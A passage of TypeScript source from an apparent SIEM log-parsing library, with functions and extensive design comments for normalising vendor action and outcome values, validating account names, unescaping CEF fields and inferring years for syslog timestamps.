 * Kaspersky `message` reading `path=C:\\temp\\svc.exe`. That string matches
 * neither an analyst's eye nor a rule regex written against the real path, and
 * it is not the path any other parser in the tree reports for the same file.
 *
 * `\n`, `\r` and `\t` are deliberately NOT decoded. They are legal CEF escapes,
 * but a non-conforming emitter that ships single backslashes — which is most of
 * them — writes Windows paths as `C:\new`, `C:\temp` and `C:\test`, and
 * decoding those would invent a newline or a tab in the middle of a file path.
 * `\\` and `\=` have no such collision: a single-backslash emitter never
 * produces either, so this pass is a no-op on its records and correct on a
 * conforming one. Single pass, so the `\` produced by `\\` is not reconsidered
 * as the start of the next escape (`C:\\new` is a path, not a newline).
 */
export function unescapeCefValue(v: string): string {
  if (!v || v.indexOf("\\") === -1) return v;
  return v.replace(/\\([\\=])/g, "$1");
}


/**
 * Message body for the ~1,100 template-generated vendor syslog parsers.
 *
 * Those parsers all read `msg=` when the vendor sends one and otherwise fell
 * back to `line.slice(0, 120)`. Two problems, both silent:
 *
 *   · 120 characters is SHORTER THAN THE PAYLOAD of an ordinary syslog line.
 *     After the RFC3164 header (`Jul 22 10:05:00 mtd morphisec: `) roughly 80
 *     remain, so any field past that vanished from the only column detection
 *     rules read. A Morphisec exploit block spelled
 *     `alert_type=exploit-prevention technique=T1055 host=FIN-WS-09
 *     severity=high status=blocked` lost `status=blocked` — the verdict — to
 *     the cut.
 *   · The header itself ate a third of the budget for no benefit: the
 *     timestamp and host are already in typed columns.
 *
 * Strip the header, then keep a bound that is generous enough to hold a real
 * vendor line (the message column is capped at 2000 downstream regardless).
 */
export function _extSyslogBody(line: string): string {
  const body = line
    .replace(/^<\d{1,3}>/, "")
    .replace(/^\w{3}\s+\d{1,2}\s+\d{2}:\d{2}:\d{2}\s+\S+\s+/, "")
    .replace(/^\d{4}-\d{2}-\d{2}[T ]\d{2}:\d{2}:\d{2}(?:\.\d+)?(?:Z|[+-]\d{2}:?\d{2})?\s+\S+\s+/, "")
    .trim();
  return (body || line).slice(0, 1000);
}

// Normalize vendor-specific action strings to a consistent set:
//   allow | block | detect | quarantine | fail | challenge
// Unrecognized values are returned as-is so no data is lost.
/**
 * `fields.outcome` answers one question — did this succeed or fail — and it is
 * the key the CSV synonym map and every cross-vendor "what failed" query point
 * at. Measured across the corpus it held FOURTEEN distinct values: 197 records
 * used success/failure, and the rest filed something else in the same column.
 *
 * Two other things were riding in it, and neither is an outcome:
 *
 *   • A LIFECYCLE STATE — "open", "New", "ACTIVE", "reopened", "FINISHED",
 *     "atRisk". A finding that is open has no outcome yet; that is the point of
 *     it being open. Filing the state here made `outcome=failure` silently skip
 *     every unresolved finding, and made the column ungroupable.
 *   • A REMEDIATION VERB — "Quarantine", "Remove". What the product DID about
 *     it, which already has a key.
 *
 * Both have canonical homes (`findingState`, `remediationAction`), so route
 * them there rather than dropping them, and only when the parser has not
 * already set that key itself. Done at the one place every parser's fields pass
 * through, for the same reason normalizeAction is: nine parsers had the same
 * shape and a tenth would have joined them.
 *
 * `blocked` is deliberately left alone. Whether a blocked request is a success
 * (the control worked) or a failure (the request did not complete) depends on
 * whose outcome is being asked about, and the record does not say — moving it
 * either way would assert an interpretation.
 */
const _OUTCOME_LIFECYCLE = /^(?:open|opened|new|active|reopened|closed|resolved|finished|complete|completed|in[-_ ]?progress|pending|dismissed|suppressed|at[-_]?risk|atrisk|remediated|confirmed|unresolved)$/i;
const _OUTCOME_REMEDIATION = /^(?:quarantine|quarantined|remove|removed|clean|cleaned|delete|deleted|restore|restored|no[-_ ]?action|not[-_ ]?remediated)$/i;

/**
 * And the column is CLOSED, which the two tiers above do not enforce.
 *
 * Its own definition in the field catalogue is "whether the action succeeded or
 * failed, where the source says so explicitly", and ECS closes `event.outcome`
 * to success / failure / unknown — of which this house already discards
 * `unknown` as carrying no information. Anything else stored here is a value the
 * column cannot mean, and the corpus held three such values on fourteen
 * records.
 *
 * Twelve of them were `blocked`, written literally by ten parsers. The
 * paragraph above is right that moving it to success or to failure asserts an
 * interpretation the record does not make — and that is precisely why it does
 * not belong in this column: where the record does not say whether the attempt
 * succeeded, the column has no answer, and an empty field says so honestly.
 * That is the same conclusion `_deriveOutcome` reaches below for the same case,
 * refusing to derive any outcome from a firewall deny. Nothing is lost by
 * refusing it here: every one of the twelve also carries `action: "block"`,
 * which is where EXNORM puts "the verdict the action column carries", the raw
 * line is stored whole, and no reader anywhere compares this field to
 * `"blocked"` — the writes were write-only.
 *
 * The other two held `okx1` and `remediatedx1`. An anchored refusal list is
 * defeated by a suffix; a pass-list is not, which is the shape used here.
 *
 * The pass-list is deliberately only `success`/`failure` and their inflections.
 * Mapping `allowed` or `granted` up to `success` would be the same assertion as
 * mapping `blocked` down to `failure`, and no corpus record states either, so
 * there is nothing to calibrate such a reading against.
 */
const _OUTCOME_SUCCESS = /^(?:success|succeeded|successful)$/i;
const _OUTCOME_FAILURE = /^(?:failure|failed|fail)$/i;

export function normalizeOutcomeFields(fields: Record<string, any> | undefined): Record<string, any> | undefined {
  if (!fields || typeof fields !== "object") return fields;
  const v = fields.outcome;
  if (typeof v !== "string" || !v.trim()) return fields;
  const t = v.trim();
  if (_OUTCOME_LIFECYCLE.test(t)) {
    const out = { ...fields };
    delete out.outcome;
    if (out.findingState === undefined) out.findingState = t;
    return out;
  }
  if (_OUTCOME_REMEDIATION.test(t)) {
    const out = { ...fields };
    delete out.outcome;
    if (out.remediationAction === undefined) out.remediationAction = t;
    return out;
  }
  if (_OUTCOME_SUCCESS.test(t)) {
    // One spelling, so the column can be grouped: a vendor's `Success` and
    // another's `success` are not two outcomes.
    return t === "success" ? fields : { ...fields, outcome: "success" };
  }
  if (_OUTCOME_FAILURE.test(t)) return t === "failure" ? fields : { ...fields, outcome: "failure" };
  const out = { ...fields };
  delete out.outcome;
  return out;
}

/**
 * The outcome the record already stated in its ACTION, for the records that
 * state it there and nowhere else.
 *
 * `outcome` is the field that answers "did it work" — ECS `event.outcome`, a
 * three-value vocabulary (success / failure / unknown), and the only
 * vendor-neutral way to ask for failed authentication. Measured over the
 * corpus: 175 records are category=authentication and 145 of them carry NO
 * outcome, while their own action says `sign_in_failure`, `login_success`,
 * `login_failed`, `user_approved`, `user_denied`, `fail` or `block`. The
 * verdict was parsed, normalised and stored one column away from the question
 * anyone asks of it.
 *
 * What this costs today, measured rather than asserted: 134 corpus records
 * state an authentication failure, and the shipped brute-force rules match a
 * message regex — `(?i)(\bfailed|\binvalid|\bincorrect)\s+(\blogin|\blogon|
 * \bauth|\bpassword)` — that matches NINE of them. Azure AD writes "FAILED
 * sign-in", Okta "INVALID_CREDENTIALS", Keycloak "LOGIN_ERROR", Duo "Duo
 * denied", radiusd "Login incorrect"; none of those is `failed login`. Filling
 * this column does not change those rules — a rule change needs the
 * false-positive bench, which needs a live database this container does not
 * have — but it is the prerequisite for a rule that asks the structured
 * question instead of guessing at a vendor's English.
 *
 * TWO TIERS, because the words differ in how much they claim.
 *
 *   1. The action NAMES the outcome: `fail`, `login_failed`, or any action
 *      carrying a `success`/`succeeded`/`failure`/`failed` token. Those words
 *      are the outcome whatever the event was about, so no category guard is
 *      needed — a `quarantine_failed` is a failed quarantine.
 *
 *   2. The allow/deny family — `allow`, `block` and the spellings
 *      normalizeAction folds into them — ONLY for an authentication record.
 *      There, "the authentication was denied" is unambiguously a failed
 *      authentication. Outside it the same word is a control decision and not
 *      an outcome: a firewall that blocks a packet performed its job
 *      successfully AND the connection failed, and ECS does not say which one
 *      `event.outcome` means. Recording either would be inventing an answer, so
 *      a firewall deny still carries no outcome.
 *
 * REFUSED: `challenge` (an MFA prompt is not a terminal outcome — the
 * authentication has not finished), `detect`, `quarantine`, `deliver` and
 * `teardown`. And a stated outcome is never overwritten: this fills an empty
 * column, it does not re-decide one the product answered itself.
 */
const _ACTION_STATES_SUCCESS = /(?:^|[_.\s-])(?:success|succeeded|successful)(?:$|[_.\s-])/i;
const _ACTION_STATES_FAILURE = /(?:^|[_.\s-])(?:failure|failed|fail)(?:$|[_.\s-])/i;
const _AUTH_ALLOW = /^(?:allow|accept|accepted|permit|permitted|granted|approved|user_approved)$/i;
const _AUTH_DENY = /^(?:block|deny|denied|reject|rejected|invalid|unauthorized|lockout|locked|user_denied)$/i;
export function _deriveOutcome(action: unknown, category: unknown): "success" | "failure" | undefined {
  const a = typeof action === "string" ? action.trim() : "";
  if (!a) return undefined;
  if (a === "login_failed") return "failure";
  if (_ACTION_STATES_FAILURE.test(a)) return "failure";
  if (_ACTION_STATES_SUCCESS.test(a)) return "success";
  if (category !== "authentication") return undefined;
  if (_AUTH_DENY.test(a)) return "failure";
  if (_AUTH_ALLOW.test(a)) return "success";
  return undefined;
}

/**
 * THE OTHER PERSON ON AN AUDIT RECORD — the account that was acted upon.
 *
 * `user.target.name` was written by the Windows pair alone (TargetUserName), 46
 * of 1,277 non-synthetic corpus records, while cloud and SaaS audit events name
 * their target under their own spellings and lost it: an Office 365
 * `MemberAdded` dropped the external contractor added to a Team, a McAfee
 * MVISION CASB `AnomalousShare` dropped the external address the file was
 * shared TO — the single most important entity in that alert — a Webex
 * `user_deactivated` dropped the account deactivated, a Google Workspace
 * `CHANGE_PASSWORD` dropped whose password changed, and an Atlassian
 * `user_added_to_group` dropped the user added.
 *
 * WHY THIS IS NOT A SPELLING ADDED TO THE MODEL'S INGEST LIST, which is where a
 * spelling normally goes. Measured over the corpus, bare `target` holds a
 * person on 2 of 16 real records. The other 14 are an EC2 instance id
 * (`i-0a9f3c1b2d8e7a44c`), a host with trailing key=value (`srv-db01
 * protocol=RDP client_ip=…`), a binary (`cmd.exe client_ip=…`), a URL path
 * (`/api/v2/users`) and JSON fragments. Routing `target` to a person column
 * would fill it with instances, hosts and paths on seven records out of eight —
 * worse than the gap, and exactly what server/ingestValueGuards.ts exists to
 * stop. So each parser lifts the target ITS OWN schema declares, where the
 * vendor's own type marker says the value is a person: `targetType: "USER"`,
 * `context[].type: "user"`, a parameter named `USER_EMAIL`, `Members[].UPN`.
 *
 * This guard is the second half of that: the shape must still be a principal,
 * because a vendor type marker can be present on a record whose value is not.
 *
 * REFUSED, each for a reason the corpus showed:
 *   · a path or URL (`/`), a Windows path (`\\`), a bare IP, a port suffix
 *   · anything carrying whitespace or `=` — that is a composed message, not a
 *     name (`root@db01.internal protocol=SSH action=open` reached here)
 *   · a Kerberos realm construct, where the local part equals the domain:
 *     `corp.example@corp.example` and `example.com@example.com` are a realm
 *     naming itself, not two people, and five corpus records look like a lost
 *     principal only because an email regex matched one
 *   · a placeholder (`x`, `-`, `n/a`, `unknown`, `null`)
 */
const _PRINCIPAL_PLACEHOLDER = /^(?:x+|v\d+|-+|n\/?a|unknown|null|none|undefined|system|anonymous)$/i;
export function targetPrincipal(v: unknown): string | undefined {
  if (typeof v !== "string") return undefined;
  const t = v.trim();
  if (!t || t.length > 254) return undefined;
  if (/[\s=,;|]/.test(t)) return undefined;          // a composed message, not a name
  if (t.includes("/")) return undefined;              // a path, a URL, krbtgt/REALM
  // A single backslash is the NetBIOS DOMAIN\user form, which splitDomainUser
  // splits downstream; anything else backslashed is a Windows path. The first
  // draft of this guard tested for TWO backslashes while the comment claimed the
  // NetBIOS form was allowed, and the name regex below has no backslash in its
  // class — so CORP\jdoe fell through both and was dropped.
  const bs = t.indexOf("\\");
  if (bs >= 0) {
    const single = bs > 0 && bs === t.lastIndexOf("\\");
    const named = /^[A-Za-z][A-Za-z0-9._-]{0,63}\\[A-Za-z][A-Za-z0-9._-]{0,63}$/.test(t);
    return single && named && !t.includes(":") ? t : undefined;
  }
  if (_PRINCIPAL_PLACEHOLDER.test(t)) return undefined;
  // An email or UPN: the one unambiguous principal shape. A realm naming
  // itself is not one.
  const at = t.indexOf("@");
  if (at > 0) {
    const local = t.slice(0, at), domain = t.slice(at + 1);
    if (!local || !domain || !domain.includes(".") || domain.includes("@")) return undefined;
    if (local.toLowerCase() === domain.toLowerCase()) return undefined;  // Kerberos realm
    return t;
  }
  // DOMAIN\user is handled by splitDomainUser downstream; a bare account name
  // must at least look like one and not like an address or an identifier.
  if (/^[A-Za-z][A-Za-z0-9._-]{1,63}$/.test(t) && !/^\d+$/.test(t)
      && !/^i-[0-9a-f]{8,}$/i.test(t)) return t;
  return undefined;
}

export function normalizeAction(action: unknown): string | undefined {
  if (action === null || action === undefined || action === "") return undefined;
  // `action` is typed string but nothing enforces it: ~900 parsers assign it
  // straight from the vendor payload, and a vendor is free to send an array.
  // Akamai's SIEM connectors emit attackData.ruleActions as a PARALLEL ARRAY
  // (`["deny"]`), and parseAkamai passed it through — so `.toLowerCase()` threw
  // TypeError from parseLogLine, OUTSIDE parseLogLineInternal's try/catch, and
  // a blocked WAF event was DISCARDED rather than degraded. Dropping a `deny`
  // is the worst possible direction for that failure. Coerce here, at the one
  // place every parser's action passes through.
  const first = Array.isArray(action)
    ? action.find(v => typeof v === "string" || typeof v === "number")
    : action;
  if (first === null || first === undefined || first === "") return undefined;
  if (typeof first === "object") return undefined;
  const raw = String(first);
  if (!raw.trim()) return undefined;
  const a = raw.toLowerCase().trim();
  // A placeholder is not a verdict. A vendor that writes "unknown" or "N/A" in
  // its action field is saying it does not know the outcome; carrying that
  // through fills the verdict column with a value an analyst reads as a
  // finding, and leaves a rule keying "not allowed" matching a record whose
  // outcome was never reported. An empty field says the same thing honestly.
  // "none"/"noaction" are deliberately NOT here — those mean the product
  // considered the event and took no action, which is an outcome.
  if (/^(?:unknown|unspecified|undefined|null|nil|n\/?a|not.?applicable|-{1,3}|\?+)$/.test(a)) return undefined;
  // …and the three shapes that are not a verdict at all, measured over the
  // corpus's 188 distinct action values.
  //
  // A NUMBER. Seven parsers put one in this column — Trivy and Defender for
  // Cloud `9001`, Puppet, Siemplify, Tekton and Entra ID `200`, cosign `7`. The
  // library already made this argument for LEEF's numeric EventID, in its own
  // words: "a PURELY NUMERIC EventID is an identifier, not a verdict.
  // `action="41"` matches no rule and, being per-event, gives the outcome
  // column unbounded cardinality." The same is true whichever field the number
  // came from, so it is refused at the chokepoint every parser's action passes
  // through rather than one parser at a time. The number stays in the message
  // and the raw line.
  if (/^[-+]?\d+(?:\.\d+)?$/.test(a)) return undefined;
  // A SERIALISER ARTIFACT. What a producer writes when there was no value:
  // `{}`, `[]`, `[object Object]`, an ellipsis, a bracketed placeholder. The
  // guard above covers the WORDS a vendor writes for "no action" and not these.
  if (/^(?:\{\}|\[\]|\[object object\]|\.{2,}|\(none\)|<none>|not_available|""|'')$/.test(a)) return undefined;
  // AN HTTP METHOD. A method says what was requested, not whether it was
  // allowed, and it has a column that means it — `fields.httpMethod`, which
  // the two corpus parsers emitting `action=GET` already fill, so the action
  // column was holding a duplicate of a value that is not a verdict.
  //
  // DELETE and CONNECT are deliberately NOT in this list, and the blast radius
  // is what said so. Both are real verbs: broadcom-email-syslog reports
  // `delete` as what it did to a message (nine parsers use it), and `connect`
  // is in the allow-mapping below — refusing it took a legitimate `allow` off
  // four records, a MQTT client connecting and Postgres, MySQL and osquery
  // connections, and on the Oracle audit record the fallback then produced the
  // literal `[7`. Refusing a genuine action to catch an HTTP one is the wrong
  // trade; these two are left to the mapping that already understands them.
  if (/^(?:get|post|put|head|patch|options|trace)$/.test(a)) return undefined;
  // `deliver` is an email-flow value in its own right (receive / deliver /
  // reject / process — exim, postfix and sendmail all emit it, and the parser
  // corpus pins it). a9a63e19 folded it into `allow` and the corpus went red
  // behind an earlier failing step. The past tense folds to it; it stays.
  if (a === "delivered") return "deliver";
  if (/^(allow|allowed|accept|accepted|permit|permitted|pass|passed|forward|forwarded|trust|trusted|ok|success|succeeded|built|build|open|opened|established|connect|connected|grant|granted|authorize|authorized|clean|safe|none|noaction|no.action|skip|skipped|exempt|exempted|whitelist|whitelisted)$/.test(a)) return "allow";
  // `teardown` is NOT here, and that is the same distinction the note below
  // draws for Alert_Erase: calling it a block claims the request was stopped
  // when it was not. A teardown is how a session normally ENDS — no vendor uses
  // the word for a denial — and `%ASA-6-302014: Teardown TCP connection …` is
  // typically the single highest-volume message an ASA emits. Mapping it to
  // `block` meant the verdict column, and every "show me what was blocked"
  // query over it, was dominated by ordinary end-of-flow.
  //
  // parseCiscoASASyslog already drew this line correctly — it tests for
  // deny/drop/reject/block first and only then emits the literal `teardown` —
  // so the distinction was made in the parser and erased here. Unrecognised
  // values pass through unchanged (see the header note), which is the honest
  // answer: a teardown is not one of allow/block/detect/quarantine/fail/
  // challenge, and saying so beats picking the wrong one.
  //
  // `close`/`closed` and `terminate`/`terminated` ARE still blocks and are
  // deliberately left alone: an EDR that reports a process terminated is
  // reporting that it killed it, and a proxy that closes a connection on policy
  // is reporting enforcement. Those words are genuinely ambiguous; `teardown`
  // is not, which is why only it moves.
  //
  // Returned lower-cased rather than left to the raw pass-through, because the
  // two parsers that produce it do not agree on case — parseCiscoASASyslog
  // lifts `Teardown` out of the message text while the `cisco` parser emits the
  // literal `teardown` — and a column used for grouping must not split one
  // outcome into two buckets over a capital letter.
  if (/^(block|blocked|deny|denied|drop|dropped|reject|rejected|reset|reset-client|reset-server|reset-both|reset-both|discard|discarded|prevent|prevented|close|closed|kill|killed|abort|aborted|terminate|terminated|refuse|refused|blacklist|blacklisted|sinkhole|sinkhol)$/.test(a)) return "block";
  if (a === "teardown") return "teardown";
  // Two vendors spell a block with a compound word, and both fell straight
  // through as-is — so a rule keying the canonical `block` could not see them:
  //   • FortiWeb: `Alert_Deny` is the WAF's ordinary enforcement verdict (alert
  //     AND deny), `Deny_No_Log` and `Block-period` are the quieter forms, and
  //     `Send_403_Forbidden` is a block delivered as a status code. A FortiWeb
  //     signature hit reached storage with the request refused and nothing in
  //     the verdict vocabulary saying so.
  //   • PAN-OS URL filtering: `block-url` and `block-ip` are blocks.
  // `Alert_Erase`/`Erase` are deliberately NOT here — FortiWeb erases the
  // sensitive data from a RESPONSE it still delivered; calling that a block
  // would claim the request was stopped when it was not.
  // Stump Industries, LLC
  if (/^(alert[_-]deny|deny[_-]no[_-]log|block[_-]period|send[_-]403[_-]forbidden|block-url|block-ip)$/.test(a)) return "block";
  // Microsoft Purview DLP states its enforcement as `BlockAccess` (and the
  // audit-only variant as `BlockAccessWithOverride`, which the user can click
  // through — that one is a challenge, not a block). Both fell through as-is.
  if (/^blockaccess$/.test(a)) return "block";
  if (/^blockaccesswithoverride$/.test(a)) return "challenge";
  // PAN-OS shows the user an interstitial they can click through (continue) or
  // unlock with a password (override). That is an interruption, not a block —
  // mapping it to `block` would report traffic as stopped that the user then
  // completed. `challenge` is the bucket that means exactly this.
  if (/^(block-continue|block-override)$/.test(a)) return "challenge";
  // `violation` is a policy engine (Google Workspace, CASB) saying it SAW a
  // breach of policy — an observation, not an enforcement — so it is a detect.
  if (/^(alert|alerted|detected|detect|monitor|monitored|observe|observed|log|logged|scan|scanned|audit|audited|flag|flagged|mark|marked|inspect|inspected|warn|warned|threat-indicator|threat.indicator|indicator|ioc|suspicious|anomaly|anomalous|violation|violated|policy[_-]?violation)$/.test(a)) return "detect";
  // `mitigated` is SentinelOne's word for it, and it was falling through
  // unmapped — so the rule that fires on a canonical block/quarantine verdict
  // could not see a SentinelOne mitigation at all.
  if (/^(quarantine|quarantined|isolate|isolated|sandbox|sandboxed|contain|contained|remediate|remediated|mitigate|mitigated|clean|cleaned|cleanedup|cleaned.up|cleanup)$/.test(a)) return "quarantine";
  // `login_failed` is a documented value in its own right — README's
  // syslog-auth section, the ExQL `action:login_failed` shortcut (whose synonym
  // table maps `logon_failed` TO it), the seeded brute-force rule's
  // `in fail,block,login_failed` — and a login failure carries more than a
  // generic `fail` does. a9a63e19 folded it into `fail`; sshd rows stopped
  // matching the documented query and three gates went red. The spelling
  // variants fold to the documented value instead; `login_failed` itself
  // passes through as it always did.
  if (/^(logon[_-]?failed|login[_-]failed|auth(?:entication)?[_-]?failed)$/.test(a)) return "login_failed";
  if (/^(fail|failed|failure|error|unauthorized|unauthenticated|invalid|invalid.credential|expire|expired|lockout|locked.out|locked|ban|banned|revoke|revoked)$/.test(a)) return "fail";
  if (/^(challenge|challenged|mfa|prompt|prompted|step.up|redirect|redirected|verify|verified|captcha|2fa|otp)$/.test(a)) return "challenge";
  // Unrecognised values are returned as-is so no data is lost — but as the
  // COERCED string, never the caller's original object.
  return raw;
}

// ── Text parsers must decline a JSON DOCUMENT ────────────────────────────────
// A text/syslog parser's gate is usually a vendor-name substring, which a
// vendor's own JSON satisfies just as well as its syslog. So whenever a
// `{`-leading line reaches the text chain, those parsers claim it AHEAD of the
// *Json parser written for it, and emit the raw blob or an all-empty template
// as the message — observed for Akeyless and Digital Shadows, whose *Syslog
// parsers intercepted their own vendors' JSON records.
//
// Today `parseJSON` short-circuits every `{`-leading line at dispatch step 1, so
// this is defence-in-depth rather than a live fix — and it is the prerequisite
// for lifting that short-circuit, which is what makes 800 shadowed parsers
// reachable (see the dispatch comment at step 1).
//
// `{` only: `[` is NOT a usable marker. Apache error, ModSecurity, Envoy access,
// Elasticsearch and WebSphere logs all open with a bracketed timestamp, and
// guarding on `[` sent ten corpus lines to the raw fallback.
export function _isJsonDoc(line: string): boolean {
  return line.charCodeAt(0) === 123 /* { */;
}

export function parseSeverityFromPRI(pri: number): { facility: number; severity: number; level: "error" | "warn" | "info" | "debug" } {
  const severity = pri & 7;
  const facility = pri >> 3;
  const level = severity <= 3 ? "error" : severity <= 5 ? "warn" : severity === 7 ? "debug" : "info";
  return { facility, severity, level };
}

// ── Helpers used by extended parsers (batches 136+) ──────────────────────────

// ── RFC3164 timestamp: deterministic UTC interpretation ──────────────────────
// Classic BSD-syslog timestamps ("Jul 21 14:30:00") carry NO timezone. The old
// code fed them to `new Date(...)`, which V8 interprets in the SERVER's local
// timezone — so the same device stream landed at different absolute times
// depending on where the SIEM happened to run (and any non-UTC server skewed
// every RFC3164 event by its UTC offset; the classic legacy-SIEM off-by-offset
// bug). Interpretation is now deterministic: UTC by default, with
// SYSLOG_TZ_OFFSET_MINUTES for fleets whose devices send local wall-clock time
// (e.g. -420 for US-Pacific DST senders). This also makes the core engine
// consistent with the custom-parser engine, which already defaulted to UTC.
export const _RFC3164_MONTHS: Record<string, number> = {
  Jan: 0, Feb: 1, Mar: 2, Apr: 3, May: 4, Jun: 5,
  Jul: 6, Aug: 7, Sep: 8, Oct: 9, Nov: 10, Dec: 11,
};
// The inverse, for rebuilding an RFC3164-shaped stamp when a 5424 line has to
// be handed to a parser whose regex anchors on the 3164 date form.
export const _MONTH_ABBR = ["Jan", "Feb", "Mar", "Apr", "May", "Jun",
                     "Jul", "Aug", "Sep", "Oct", "Nov", "Dec"];
export const _SYSLOG_TZ_OFFSET_MIN = (() => {
  const v = parseInt(process.env.SYSLOG_TZ_OFFSET_MINUTES ?? "0", 10);
  return Number.isFinite(v) && Math.abs(v) <= 14 * 60 ? v : 0;
})();
// How far ahead of "now" a year-less stamp may legitimately land before we
// conclude it belongs to the previous year. Must comfortably exceed real device
// clock skew and timezone misconfiguration — SYSLOG_TZ_OFFSET_MINUTES itself
// permits |14h| — so a genuinely-current event is never pushed back a year.
export const _YEARLESS_FUTURE_TOLERANCE_MS = 26 * 60 * 60 * 1000;
// Only ever consults the year AFTER this one within the tolerance window above,
// i.e. within ~a day of a New Year boundary; this guard keeps a legitimately
// old January archive from being dragged forward.
export const _YEARLESS_STALE_MS = 300 * 24 * 60 * 60 * 1000;

/**
 * Choose the year for a timestamp format that does not carry one (RFC-3164
 * syslog, Snort fast-alert, klog, …) and return it as epoch ms in UTC.
 *
 * Stamping the CURRENT year unconditionally is wrong whenever the month/day is
 * later in the year than today: an "Oct 15" line read on Aug 1 is from LAST
 * October — this October has not happened yet. That is the normal case for a
 * spool replay after an outage, a re-forwarded archive, or any device catching
 * up, and the consequence is severe: a future-stamped event sorts to the top of
 * every time-ordered view, falls outside every retention window, and can never
 * be joined by time-windowed correlation. The rule used to special-case only
 * December-arriving-in-January, so every other backdated month was stamped
 * months into the future.
 *
 * The rule is now simply "the most recent occurrence of this month/day that is
 * not meaningfully in the future", with a symmetric forward roll that only
 * engages within ~a day of a New Year boundary (a "Jan 01 00:05" line read at
 * 23:59 on Dec 31 belongs to the year about to start, not the one ending).
 */
export function _yearlessUtcMs(
  mon: number, day: number, hh: number, mi: number, ss: number, ms: number, offsetMin: number,
): number {
  const nowMs = Date.now();
  const stamp = (y: number) => Date.UTC(y, mon, day, hh, mi, ss, ms) - offsetMin * 60_000;
  const year = new Date(nowMs).getUTCFullYear();
  let t = stamp(year);
  if (t - nowMs > _YEARLESS_FUTURE_TOLERANCE_MS) {
    t = stamp(year - 1);
  } else if (nowMs - t > _YEARLESS_STALE_MS) {
    const forward = stamp(year + 1);
    if (forward - nowMs <= _YEARLESS_FUTURE_TOLERANCE_MS) t = forward;
  }
  return t;
}

/**
 * A yearless header has to be GUESSED at, and `_yearlessUtcMs` above guesses as
 * well as anything can from a month and a day alone. But some devices state the
 * instant twice: a yearless RFC-3164 header AND an absolute epoch in the body —
 * Meraki puts one straight after the hostname, a Juniper IDP record writes
 * `IDP: at <epoch>`, a Huawei USG session teardown carries BeginTime/EndTime.
 * When the record says which year it is there is nothing to infer, and three
 * parsers were guessing anyway and landing a year in the future: an event
 * stamped 2026 that happened in 2025 sorts above everything forever, can never
 * be joined by a time-windowed correlation, and outlives every retention pass.
 *
 * Deliberately conservative, for the reason `_epochToken` documents below: an
 * epoch is the only format here with no punctuation of its own, so a bare
 * `1[5-9]\d{8}` matches ANY large counter — a byte count, an id, a phone
 * number. (A Code42 record's `file_size=1699999999` once became its event
 * time.) The whole guard is therefore one question: with that year swapped in,
 * does the header land within two hours of the number? Only then are the two
 * describing the same moment, and only the year was ever in question.
 *
 * That one window is the entire test, on purpose. An earlier draft also
 * required the month and day to match, which turns out to be strictly implied
 * by a ±2h window — no test could tell the two versions apart — while wrongly
 * rejecting a header at 23:59 whose epoch reads 00:01 the next day. A branch
 * nothing can distinguish is not a safeguard; it is an untested claim.
 *
 * The `setUTCFullYear` rollover (Feb 29 → Mar 1 in a non-leap year) needs no
 * separate check either: it moves the instant by a day, which the window then
 * rejects on its own.
 */
const _EPOCH_YEAR_MAX_SKEW_MS = 2 * 3600 * 1000;
export function _yearFromEmbeddedEpoch(line: string, inferred: Date): Date {
  if (!Number.isFinite(inferred.getTime())) return inferred;
  for (const m of line.matchAll(/\b(1[5-9]\d{8}|20\d{8})\b/g)) {
    const stated = new Date(Number(m[1]) * 1000);
    if (!Number.isFinite(stated.getTime())) continue;
    if (stated.getUTCFullYear() === inferred.getUTCFullYear()) continue;
    const fixed = new Date(inferred.getTime());
    fixed.setUTCFullYear(stated.getUTCFullYear());
    if (Math.abs(fixed.getTime() - stated.getTime()) > _EPOCH_YEAR_MAX_SKEW_MS) continue;
    return fixed;
  }
  return inferred;
}

// Per-source override (Log Sources → parserConfig.timezoneOffsetMinutes) wins
// over the global env default — Splunk-props-style per-device timezones.
export function _syslogOffsetMin(tzOffsetMinutes?: number): number {
  return tzOffsetMinutes !== undefined && Number.isFinite(tzOffsetMinutes) && Math.abs(tzOffsetMinutes) <= 14 * 60
    ? tzOffsetMinutes : _SYSLOG_TZ_OFFSET_MIN;
}

export function _parseRfc3164Utc(ts: string, tzOffsetMinutes?: number): Date | null {
  const m = ts.match(/^([A-Z][a-z]{2})\s+(\d{1,2})\s+(\d{2}):(\d{2}):(\d{2})/);
  if (!m) return null;
  const mon = _RFC3164_MONTHS[m[1]];
  if (mon === undefined) return null;
  const t = _yearlessUtcMs(
    mon, parseInt(m[2], 10), parseInt(m[3], 10), parseInt(m[4], 10), parseInt(m[5], 10), 0,
    _syslogOffsetMin(tzOffsetMinutes),
  );
  const d = new Date(t);
  return isNaN(d.getTime()) ? null : d;
}

/**
 * A timestamp a parser has already matched, read as UTC.
 *
 * Six parsers share one shape — a regex alternating an ISO-ish stamp with a
 * yearless RFC-3164 one — and then hand whichever matched straight to
 * `new Date()`. That is wrong on BOTH branches, and V8 makes it wrong silently:
 *
 *   new Date("Jul 28 14:32:11")       -> 2001-07-28   (no year -> V8 uses 2001)
 *   new Date("2023-07-28 14:32:11")   -> the SERVER's local time, not the
 *                                        device's, because a date-time with no
 *                                        zone is implementation-local
 *
 * The first is the severe one. A record stamped 2001 is twenty-five years in
 * the past: every time-windowed correlation rule skips it, retention drops it,
 * and it never appears on a dashboard. The corpus has six such records, all
 * network-switch lines — link down, 802.1X failures, telnet access denied —
 * which is exactly the traffic a SIEM is bought for.
 *
 * `_parseRfc3164Utc` has always existed for the first case and the
 * `event-time-survives-the-collectors-timezone` work fixed the second
 * elsewhere; one parser (kerberos) already did both inline, with a comment
 * naming this bug. The other five bypassed both. This is that parser's
 * expression, lifted out so there is one definition rather than six chances to
 * get it wrong.
 */
export function _matchedTimestampUtc(ts: unknown): Date | null {
  if (typeof ts !== "string") return null;
  const s = ts.trim();
  if (!s) return null;
  if (/^[A-Za-z]{3}\s+\d{1,2}\s+\d{2}:\d{2}:\d{2}/.test(s)) return _parseRfc3164Utc(s);
  // splunkd.log: `07-28-2023 14:32:11.123 -0500` — month first, the fraction,
  // then the daemon's own offset. V8's legacy parser happens to accept the
  // whole shape, and reads the stamp as COLLECTOR-local when the offset is
  // absent; this branch is explicit on both counts, so the answer depends on
  // neither the runtime's fallback grammar nor where the collector runs.
  const us = s.match(/^(\d{2})-(\d{2})-(\d{4})[ T](\d{2}):(\d{2}):(\d{2})(?:\.(\d{1,3})\d*)?(?:\s*([+-])(\d{2}):?(\d{2}))?$/);
  if (us) {
    const mo = +us[1], da = +us[2], y = +us[3], hh = +us[4], mi = +us[5], ss = +us[6];
    if (mo < 1 || mo > 12 || da < 1 || da > 31 || hh > 23 || mi > 59 || ss > 59) return null;
